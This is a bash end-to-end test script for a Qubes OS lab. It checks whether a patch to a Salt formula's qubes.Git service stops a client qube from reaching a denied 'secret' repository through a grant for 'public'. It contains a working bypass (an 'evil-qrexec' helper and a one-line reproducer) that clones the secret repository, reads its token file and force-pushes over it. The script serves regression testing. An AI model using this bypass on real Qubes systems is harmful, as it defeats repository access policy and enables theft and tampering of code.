#!/bin/bash
# Lane RESUBMIT-CODE-unman-shaker: unman/shaker#36 end to end on the formula's own template (debian-13-xfce), with
# real qrexec and the formula's own Salt states, on a standing Qubes OS 4.3.2 lab. Throwaway qubes:
#   e2e-rcus-git   the sys-git role, prefs as git/create.sls sets them (debian-13-xfce, no netvm, 400/800 MB, 2 vcpus)
#   e2e-rcus-gitc  a client qube on debian-13-xfce (/bin/sh is dash, as on any Debian qube)
# usage: run.sh env | setup | apply main|pr|reverted | repos | test <arm> | anyrepo <arm> | cleanup
set -u
D=/root/e2e/RCUS; S=e2e-rcus-git; C=e2e-rcus-gitc; POL=/etc/qubes/policy.d/29-e2e-rcus-git.policy
run() { echo "+ [$1] $2"; qvm-run -q --pass-io --no-gui -u "${3:-user}" "$1" "$2" </dev/null; echo "  (rc=$?)"; }
policy_one() { cat > $POL <<P
# temporary, lane RESUBMIT-CODE-unman-shaker: git/README "Access control" per-repository rule
# (allow instead of ask), limited to the test qubes
qubes.Git  +public  $C  @anyvm  allow target=$S
qubes.Git  *        $C  @anyvm  deny
P
}
policy_any() { cat > $POL <<P
# temporary, lane RESUBMIT-CODE-unman-shaker: git/README "QUBE2" rule, any repository
# (allow instead of ask), limited to the test qubes
qubes.Git  *  $C  @anyvm  allow target=$S
P
}
case "$1" in
env)
  echo "# $(date -u)"; echo "boot_id $(cat /proc/sys/kernel/random/boot_id)"
  cat /etc/qubes-release; rpm -q qubes-core-dom0 qubes-core-qrexec qubes-mgmt-salt-dom0 salt
  xl info | grep -E 'xen_version|xen_extra|sharing'; uname -r
  ;;
setup)
  for q in $S $C; do qvm-check -q $q 2>/dev/null && { echo "$q exists, refusing"; exit 1; }; done
  test -e $POL && { echo "$POL exists, refusing"; exit 1; }
  qvm-create -q --class AppVM --template debian-13-xfce --label gray $S
  qvm-prefs -q $S netvm ''; qvm-prefs -q $S memory 400; qvm-prefs -q $S maxmem 800; qvm-prefs -q $S vcpus 2
  qvm-features $S service.cups ''; qvm-features $S service.cups-browsed ''
  qvm-create -q --class AppVM --template debian-13-xfce --label gray $C
  qvm-prefs -q $C netvm ''; qvm-prefs -q $C memory 400; qvm-prefs -q $C maxmem 800
  qvm-start -q $S; qvm-start -q $C
  for q in $S $C; do
    echo "\$ qvm-prefs $q (template netvm memory maxmem vcpus)"
    for p in template netvm memory maxmem vcpus; do echo "  $p=$(qvm-prefs $q $p)"; done
    run $q 'cat /etc/debian_version; git --version; readlink -f /bin/sh'
  done
  policy_one; cat $POL
  ;;
apply)
  K=$2
  test -e /srv/salt/git && { echo "/srv/salt/git exists, refusing"; exit 1; }
  cp -a $D/xfer/$K /srv/salt/git
  echo "+ [dom0] sha256sum /srv/salt/git/qubes.Git   ($K files)"; sha256sum /srv/salt/git/qubes.Git
  echo "+ [dom0] qubesctl --skip-dom0 --show-output --targets=$S state.apply git.install"
  qubesctl --skip-dom0 --show-output --targets=$S state.apply git.install 2>&1
  echo "+ [dom0] qubesctl --skip-dom0 --show-output --targets=$C state.apply git.install_client"
  qubesctl --skip-dom0 --show-output --targets=$C state.apply git.install_client 2>&1
  rm -rf /srv/salt/git
  run $S 'sha256sum /etc/qubes-rpc/qubes.Git /rw/bind-dirs/etc/qubes-rpc/qubes.Git; grep -c QREXEC_SERVICE_ARGUMENT /etc/qubes-rpc/qubes.Git' root
  run $C 'ls -l ~/bin; tail -3 ~/.gitconfig; readlink -f /bin/sh'
  ;;
repos)
  run $S 'set -e; cd ~; for r in public secret; do rm -rf repos/$r; git init -q --bare -b master repos/$r; rm -rf /tmp/seed; git init -q -b master /tmp/seed; cd /tmp/seed; echo "$r contents" > README; [ $r = secret ] && echo "TOKEN=only-for-trusted-qubes" > key.txt; git add -A; git -c user.name=srv -c user.email=srv@e2e commit -qm "$r initial"; git push -q ~/repos/$r master; cd ~; done; for r in public secret; do echo "$r: $(git -C repos/$r log --oneline master | tr "\n" " ")"; done'
  ;;
test)
  K=$2
  echo "# $(date -u)"
  run $C 'mkdir -p ~/bin; cat > ~/bin/evil-qrexec <<"X"
#!/bin/sh
# same as git-qrexec, but names repository "public" in the qrexec call and "secret" on stdin
(echo $GIT_EXT_SERVICE 3 secret; exec cat) | qrexec-client-vm e2e-rcus-git qubes.Git+public
X
chmod +x ~/bin/evil-qrexec; rm -rf ~/t; mkdir ~/t'
  echo "=== [$K] normal use: clone, commit, push public with the shipped git-qrexec (remote as add-remote sets it, VM name $S)"
  run $C "export PATH=~/bin:\$PATH; cd ~/t && git clone -q 'ext::git-qrexec $S 3 public' public && cd public && cat README && echo $K >> README && git -c user.name=cli -c user.email=cli@e2e commit -qam 'client $K' && git push -q origin master && git log --oneline -1"
  run $S "git -C ~/repos/public log --oneline -2"
  echo "=== [$K] normal use: fetch public in a second repo set up like the README (git init + remote + pull)"
  run $C "export PATH=~/bin:\$PATH; mkdir ~/t/p2 && cd ~/t/p2 && git init -q && git remote add sg 'ext::git-qrexec $S 3 public' && git pull -q sg master && git log --oneline -1"
  echo "=== [$K] policy: clone secret with the shipped git-qrexec (qubes.Git+secret is denied)"
  run $C "export PATH=~/bin:\$PATH; cd ~/t && timeout 30 git clone -q 'ext::git-qrexec $S 3 secret' secret-direct 2>&1 | tail -2; ls secret-direct 2>&1"
  echo "=== [$K] one-line reproducer: ask for qubes.Git+public, name secret on stdin"
  run $C "printf 'git-upload-pack 3 secret\n0000' | timeout 30 qrexec-client-vm $S qubes.Git+public | head -c 200 | cat -v; echo"
  echo "=== [$K] attack: clone secret through the public grant"
  run $C "export PATH=~/bin:\$PATH; cd ~/t && timeout 30 git clone -q ext::evil-qrexec stolen 2>&1 | tail -2; cat stolen/key.txt 2>&1"
  echo "=== [$K] attack: force-push into secret through the public grant"
  run $C "export PATH=~/bin:\$PATH; cd ~/t && rm -rf x && git init -q -b master x && cd x && echo overwritten > README && git add README && git -c user.name=evil -c user.email=evil@e2e commit -qm 'overwritten by client' && timeout 30 git push -q --force ext::evil-qrexec master:master 2>&1 | tail -2; echo push-done"
  run $S "git -C ~/repos/secret log --oneline master; tail -4 /tmp/log2"
  ;;
anyrepo)
  K=$2
  echo "# $(date -u)"
  policy_any; echo "+ [dom0] policy now:"; cat $POL
  echo "=== [$K] README's QUBE2 rule: clone secret with the shipped git-qrexec (any repository allowed)"
  run $C "export PATH=~/bin:\$PATH; cd ~/t && rm -rf secret-any && timeout 30 git clone -q 'ext::git-qrexec $S 3 secret' secret-any 2>&1 | tail -2; git -C secret-any log --oneline -1 2>&1; cat secret-any/key.txt 2>&1"
  echo "=== [$K] a call with no argument (plain qubes.Git), secret on stdin"
  run $C "printf 'git-upload-pack 3 secret\n0000' | timeout 30 qrexec-client-vm $S qubes.Git | head -c 200 | cat -v; echo"
  run $S "tail -2 /tmp/log2"
  policy_one; echo "+ [dom0] policy restored:"; cat $POL
  ;;
cleanup)
  for q in $S $C; do qvm-kill -q $q 2>/dev/null; qvm-remove -q -f $q; done
  rm -f $POL; rm -rf /srv/salt/git
  for q in $S $C; do qvm-check -q $q 2>/dev/null && echo "$q still exists" || echo "$q removed"; done
  ls $POL /srv/salt/git 2>&1
  ;;
esac
